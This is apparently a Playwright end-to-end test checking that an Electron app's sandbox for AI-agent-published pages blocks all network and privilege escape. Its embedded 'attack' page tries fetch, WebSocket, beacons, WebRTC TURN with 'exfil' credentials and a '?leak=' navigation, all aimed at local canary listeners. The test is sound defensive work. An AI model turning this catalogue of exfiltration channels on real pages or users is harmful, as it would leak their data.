import { test, expect, _electron as electron, type Page } from '@playwright/test';
import * as dgram from 'dgram';
import * as net from 'net';
import * as fs from 'fs';
import * as http from 'http';
import * as os from 'os';
import * as path from 'path';
import { launchSandboxed, recordValues, removeHome, stepShot, writeNodeCli } from './fixture.mjs';
import { DEV_URL, apiPort } from './ports.mjs';

/**
 * The artifacts' loop in the real app (§11 of the artifacts plan), built across A1 to A4: this is A1's part, steps 1
 * to 5. A published page is an agent's code; it runs in the view (services/artifacts/view.ts) and must reach nothing.
 *
 * 1. Two agents of one project, A and B, run a stand-in for claude that calls mcp-artifacts (tars-artifacts) through
 *    the HTTP entry Tars writes into claude's config, each with its own terminal token.
 * 2. A publishes a page that is the plan's probe: it tries every way out it can (fetch, XHR, WebSocket,
 *    EventSource, sendBeacon, a form, a dynamic import, a nested frame, prefetch, a remote image and stylesheet,
 *    window.open, navigating the top frame and itself, WebRTC towards a STUN address and towards a TURN server over
 *    TCP (`turn:...?transport=tcp` and `turns:`, the Audit's B1 on #854: WebRTC's sockets pass no request allowlist
 *    and no CSP rule), clipboard, geolocation, require, process, electronAPI), each aimed at a canary of this spec:
 *    an HTTP listener, a UDP listener and a TCP listener.
 * 3. The window lists the artifact, and shows version 1 in the view (artifacts:show, until F1 draws the panel).
 * 4. After 5 seconds the three canaries count 0: no HTTP request, no UDP packet, no TCP connection. The window was
 *    told of the refused navigation and window (artifacts:linkRefused). The page saw no require, no process and no
 *    electronAPI. A click Playwright sends into the view arrives trusted (S9, for A2's comment picking).
 * 5. B's artifact_update on A's artifact is refused, naming A, and the history still shows one version.
 * Red on main (58f2863b44): no tars-artifacts entry in claude's config, no artifacts.list in the window. Red on
 * f5035a6f88 at step 4: the TURN requests reached the TCP canary (no proxy on the artifacts session).
 * The artefact: values.json (the canaries' logs, the page's own findings, the refusals the window was told, each
 * stand-in's calls), the screenshots of steps 3 and 4.
 * Reproduce: npx playwright test e2e/artifacts-comment-loop.spec.ts
 */

function attackPage(port: number, tcpPort: number): string {
  const c = `http://127.0.0.1:${port}`;
  return `<!doctype html><html><head><meta charset="utf-8">
<link rel="prefetch" href="${c}/link-prefetch"><link rel="dns-prefetch" href="${c}/dns-prefetch">
<link rel="stylesheet" href="${c}/css">
</head><body><h1>attack</h1>
<img src="${c}/img"><iframe src="${c}/nested-frame"></iframe>
<form id="f" action="${c}/form" method="post"><input name="x" value="1"></form>
<script>
const r = {};
const t = (k, f) => { try { r[k] = String(f()); } catch (e) { r[k] = 'threw: ' + e.name; } };
t('require', () => typeof require);
t('process', () => typeof process);
t('electronAPI', () => typeof window.electronAPI);
t('origin', () => self.origin);
t('windowOpen', () => window.open('${c}/popup'));
t('topNavigate', () => { top.location = '${c}/top-nav'; return 'set'; });
fetch('${c}/fetch').then(() => r.fetch = 'resolved', () => r.fetch = 'rejected');
fetch('data.json').then(x => x.text()).then(x => r.fetchOwn = 'ok ' + x.length, () => r.fetchOwn = 'rejected');
t('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', '${c}/xhr'); x.send(); return 'sent'; });
t('websocket', () => { new WebSocket('ws://127.0.0.1:${port}/ws'); return 'made'; });
t('beacon', () => navigator.sendBeacon('${c}/beacon', 'x'));
t('eventSource', () => { new EventSource('${c}/sse'); return 'made'; });
t('formSubmit', () => { document.getElementById('f').submit(); return 'submitted'; });
t('importDyn', () => { import('${c}/import.js').catch(() => {}); return 'called'; });
t('webrtc', () => { const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${port}' }] }); p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)); return 'made'; });
t('turnTcp', () => { const p = new RTCPeerConnection({ iceServers: [{ urls: 'turn:127.0.0.1:${tcpPort}?transport=tcp', username: 'exfil-username', credential: 'x' }] }); p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)); return 'made'; });
t('turnsTcp', () => { const p = new RTCPeerConnection({ iceServers: [{ urls: 'turns:127.0.0.1:${tcpPort}?transport=tcp', username: 'exfil2', credential: 'x' }] }); p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)); return 'made'; });
window.__clicks = [];
document.addEventListener('click', e => window.__clicks.push({ trusted: e.isTrusted, target: e.target && e.target.tagName }));
t('clipboardWrite', () => { navigator.clipboard.writeText('x').then(() => r.clipboard = 'written', () => r.clipboard = 'refused'); return 'called'; });
t('geolocation', () => { navigator.geolocation.getCurrentPosition(() => r.geo = 'got', e => r.geo = 'refused ' + e.code); return 'called'; });
setTimeout(() => {
  window.__r = r;
  setTimeout(() => { location.href = '${c}/self-nav?leak=' + encodeURIComponent(JSON.stringify(r).slice(0, 200)); }, 300);
}, 1500);
</script></body></html>`;
}

function standIn(home: string, site: string): string {
  return writeNodeCli(path.join(home, 'cli-claude.cjs'), [
    "const fs = require('fs'); const path = require('path');",
    "if (process.argv.includes('--version')) { console.log('2.1.312 (Claude Code)'); process.exit(0); }",
    `const home = ${JSON.stringify(home)}; const site = ${JSON.stringify(site)};`,
    "const me = process.env.CLAUDE_AGENT_ID;",
    "const seen = { calls: [] };",
    "const done = () => fs.writeFileSync(path.join(home, `seen-${me}.json`), JSON.stringify(seen, null, 2));",
    "const waitFor = async (file) => { for (let i = 0; i < 600 && !fs.existsSync(file); i++) await new Promise(r => setTimeout(r, 200)); return fs.readFileSync(file, 'utf8'); };",
    "(async () => {",
    "  try {",
    "    const at = process.argv.indexOf('--mcp-config');",
    "    const files = [...(at >= 0 ? [process.argv[at + 1]] : []), path.join(home, '.claude.json')];",
    "    const cfg = Object.assign({}, ...files.reverse().map(f => { try { return JSON.parse(fs.readFileSync(f, 'utf8')).mcpServers || {}; } catch { return {}; } }));",
    "    const entry = cfg['tars-artifacts'];",
    "    if (!entry || entry.type !== 'http') throw new Error('no HTTP entry for tars-artifacts');",
    "    const headers = Object.fromEntries(Object.entries(entry.headers || {}).map(([k, v]) => [k, String(v).replace(/\\$\\{([A-Za-z0-9_]+)\\}/g, (_, n) => process.env[n] || '')]));",
    "    const post = (body) => fetch(entry.url, { method: 'POST', headers: { 'Content-Type': 'application/json', Accept: 'application/json, text/event-stream', ...headers }, body: JSON.stringify(body) });",
    "    const messages = text => text.split('\\n').filter(l => l.startsWith('data:')).map(l => { try { return JSON.parse(l.slice(5)); } catch { return null; } }).filter(Boolean);",
    "    await post({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: 'claude', version: '2.1.312' } } });",
    "    let id = 10;",
    "    const call = async (name, args) => {",
    "      const r = await post({ jsonrpc: '2.0', id: ++id, method: 'tools/call', params: { name, arguments: args } });",
    "      const m = messages(await r.text()).find(x => x.id === id) || {};",
    "      const result = { name, isError: !!(m.result && m.result.isError), text: (m.result && m.result.content || []).map(c => c.text || '').join('\\n').slice(0, 2000) };",
    "      seen.calls.push(result); done(); return result;",
    "    };",
    "    if (me === 'a') {",
    "      const published = await call('artifact_publish', { kind: 'page', title: 'Probe page', path: site });",
    "      fs.writeFileSync(path.join(home, 'published'), (/art-[0-9a-f]{12}/.exec(published.text) || [])[0] || '');",
    "    } else {",
    "      const art = await waitFor(path.join(home, 'published'));",
    "      await call('artifact_update', { id: art, base_version: 1, content: '<p>B was here</p>' });",
    "    }",
    "  } catch (e) { seen.error = String(e && e.message || e); }",
    "  seen.finished = true; done();",
    "})();",
    "process.stdout.write('stand-in ready\\r\\n');",
    'process.stdin.resume();',
    '',
  ].join('\n'));
}

type Seen = { calls: Array<{ name: string; isError: boolean; text: string }>; error?: string; finished?: boolean };
type Api = { electronAPI: { artifacts: {
  list(q?: Record<string, unknown>): Promise<{ success: boolean; items: Array<{ id: string; title: string; publisherId: string; head: number }> }>;
  get(q: { id: string; open?: boolean }): Promise<{ success: boolean; versions: Array<{ version: number; author: string }> }>;
  show(q: { id: string; version: number; bounds: { x: number; y: number; width: number; height: number } }): Promise<{ success: boolean; error?: string }>;
  onLinkRefused(cb: (e: { id: string | null; url: string }) => void): () => void;
} } };

test('a published page runs in the view and reaches nothing; its publisher alone may change it', async () => {
  test.setTimeout(240_000);
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'dorothy-e2e-artifacts-loop-'));
  const project = path.join(home, 'projects', 'harbor');
  const site = path.join(home, 'site');
  const dir = path.join(home, '.tars');
  for (const d of [project, site, dir]) fs.mkdirSync(d, { recursive: true });

  // The canaries: what reaches them is the measurement, not what the page says of itself.
  const hits: string[] = [];
  const udpHits: string[] = [];
  const canary = http.createServer((req, res) => { hits.push(req.url ?? ''); res.end('canary'); });
  await new Promise<void>(r => canary.listen(0, '127.0.0.1', () => r()));
  const port = (canary.address() as { port: number }).port;
  const udp = dgram.createSocket('udp4');
  udp.on('message', (m, from) => udpHits.push(`${m.length} bytes from ${from.address}`));
  await new Promise<void>(r => udp.bind(port, '127.0.0.1', () => r()));
  const tcpHits: Array<{ bytes: number }> = [];
  const tcp = net.createServer(sock => {
    const hit = { bytes: 0 };
    tcpHits.push(hit);
    sock.on('data', d => { hit.bytes += d.length; });
    sock.on('error', () => undefined);
  });
  await new Promise<void>(r => tcp.listen(0, '127.0.0.1', () => r()));
  const tcpPort = (tcp.address() as { port: number }).port;

  fs.writeFileSync(path.join(site, 'index.html'), attackPage(port, tcpPort));
  fs.writeFileSync(path.join(site, 'data.json'), '{"own":true}');
  const cli = standIn(home, site);
  const base = { character: 'robot', provider: 'claude', status: 'idle', skills: [], cliPath: cli, role: 'worker', projectPath: project, createdAt: '2026-12-08T08:00:00.000Z', lastActivity: '2026-12-08T08:00:00.000Z' };
  fs.writeFileSync(path.join(dir, 'agents.json'), JSON.stringify([{ ...base, id: 'a', name: 'Harbor Writer' }, { ...base, id: 'b', name: 'Harbor Reviewer' }], null, 2));
  fs.writeFileSync(path.join(dir, 'projects.json'), JSON.stringify([project]));
  fs.writeFileSync(path.join(dir, 'app-settings.json'), JSON.stringify({ autoStartAgentsOnLaunch: false, ollamaBaseUrl: 'http://127.0.0.1:9' }));
  const resources = path.join(home, 'resources');
  fs.mkdirSync(path.join(resources, 'mcp-artifacts', 'dist'), { recursive: true });
  fs.copyFileSync(path.resolve('mcp-artifacts', 'dist', 'bundle.js'), path.join(resources, 'mcp-artifacts', 'dist', 'bundle.js'));
  fs.copyFileSync(path.resolve('mcp-artifacts', 'package.json'), path.join(resources, 'mcp-artifacts', 'package.json'));
  const seenBy = (id: string): Seen | undefined => { try { return JSON.parse(fs.readFileSync(path.join(home, `seen-${id}.json`), 'utf8')); } catch { return undefined; } };
  const values: Record<string, unknown> = { canaryPort: port };
  const keep = (more: Record<string, unknown>) => { Object.assign(values, more); recordValues(values); };

  const app = await launchSandboxed(electron, home, {
    env: { NODE_ENV: 'development', DOROTHY_DEV_URL: DEV_URL, DOROTHY_API_PORT: apiPort(31532), DOROTHY_E2E: '1' },
  });
  try {
    // The app's window by its address: the view is a page of its own in Playwright's list too (A0, 2026-12-08).
    const page = await app.firstWindow();
    await page.goto(`${DEV_URL}/agents`, { waitUntil: 'domcontentloaded' });
    await page.waitForFunction(() => !!(window as unknown as { electronAPI?: unknown }).electronAPI, undefined, { timeout: 60_000 });
    const dist = path.resolve('electron', 'dist');
    await app.evaluate(async (_e, { resources, dist }) => {
      const was = process.resourcesPath;
      Object.defineProperty(process, 'resourcesPath', { value: resources, configurable: true, writable: true });
      try {
        await process.mainModule!.require(`${dist}/services/mcp-orchestrator.js`).setupMcpOrchestrator({});
      } finally {
        Object.defineProperty(process, 'resourcesPath', { value: was, configurable: true, writable: true });
      }
    }, { resources, dist });

    // 1, 2. A publishes the probe; B, later, tries to change it.
    type Win = { electronAPI: { agent: { start(p: { id: string; prompt: string }): Promise<unknown> } } };
    for (const id of ['a', 'b']) await page.evaluate(i => (window as unknown as Win).electronAPI.agent.start({ id: i, prompt: '' }), id);
    try {
      await expect.poll(() => ['a', 'b'].filter(id => seenBy(id)?.finished).length, { timeout: 150_000 }).toBe(2);
    } finally {
      keep({ seen: { a: seenBy('a') ?? null, b: seenBy('b') ?? null } });
    }
    const a = seenBy('a')!;
    const b = seenBy('b')!;
    expect(a.error).toBeUndefined();
    expect(a.calls[0].isError, a.calls[0].text).toBe(false);
    const art = /art-[0-9a-f]{12}/.exec(a.calls[0].text)![0];

    // 3. The window lists it, and shows version 1 in the view.
    await page.evaluate(() => {
      const w = window as unknown as Api & { __refused: Array<{ id: string | null; url: string }> };
      w.__refused = [];
      w.electronAPI.artifacts.onLinkRefused(e => w.__refused.push(e));
    });
    const listed = await page.evaluate(() => (window as unknown as Api).electronAPI.artifacts.list());
    keep({ listed: listed.items });
    expect(listed.items.map(i => [i.id, i.title, i.publisherId, i.head])).toEqual([[art, 'Probe page', 'a', 1]]);
    const shown = await page.evaluate((id) => (window as unknown as Api).electronAPI.artifacts.show({ id, version: 1, bounds: { x: 0, y: 120, width: 800, height: 600 } }), art);
    expect(shown).toEqual({ success: true });
    let viewPage: Page | undefined;
    await expect.poll(() => { viewPage = app.windows().find(w => w.url().startsWith(`tars-artifact://${art}/`)); return !!viewPage; }, { timeout: 15_000 }).toBe(true);
    await stepShot(page, 'step-3-shown');

    // 4. Five seconds of the page trying, then the canaries.
    await page.waitForTimeout(5_000);
    // S9: one click from Playwright into the view, as A2's comment picking will need it: it must arrive trusted.
    await viewPage!.mouse.click(40, 40);
    const clicks = await viewPage!.evaluate(() => (window as unknown as { __clicks?: Array<{ trusted: boolean }> }).__clicks ?? null).catch(() => null);
    const findings = await viewPage!.evaluate(() => (window as unknown as { __r?: Record<string, string> }).__r ?? null).catch((e: Error) => `unreadable: ${e.message}`);
    const told = await page.evaluate(() => (window as unknown as { __refused: Array<{ id: string | null; url: string }> }).__refused);
    const viewUrl = viewPage!.url();
    keep({ hits, udpHits, tcpHits, findings, told, viewUrl, clicks });
    await stepShot(page, 'step-4-after');
    expect(hits).toEqual([]);
    expect(udpHits).toEqual([]);
    expect(tcpHits).toEqual([]);
    expect(clicks).toEqual([expect.objectContaining({ trusted: true })]);
    expect(viewUrl.startsWith(`tars-artifact://${art}/v1/`)).toBe(true);
    expect(told.map(t => new URL(t.url).pathname)).toEqual(expect.arrayContaining(['/popup', '/top-nav']));
    expect(told.every(t => t.id === art)).toBe(true);
    if (findings && typeof findings === 'object') {
      expect(findings).toMatchObject({ require: 'undefined', process: 'undefined', electronAPI: 'undefined' });
      expect(findings.fetchOwn ?? 'rejected').toBe('rejected');
    }

    // 5. B could not change it.
    expect(b.error).toBeUndefined();
    expect(b.calls[0].isError).toBe(true);
    expect(b.calls[0].text).toMatch(/Harbor Writer/);
    const history = await page.evaluate((id) => (window as unknown as Api).electronAPI.artifacts.get({ id }), art);
    expect(history.versions.map(v => [v.version, v.author])).toEqual([[1, 'publisher']]);
  } finally {
    await app.close().catch(() => undefined);
    canary.close();
    udp.close();
    tcp.close();
    await removeHome(home);
  }
});
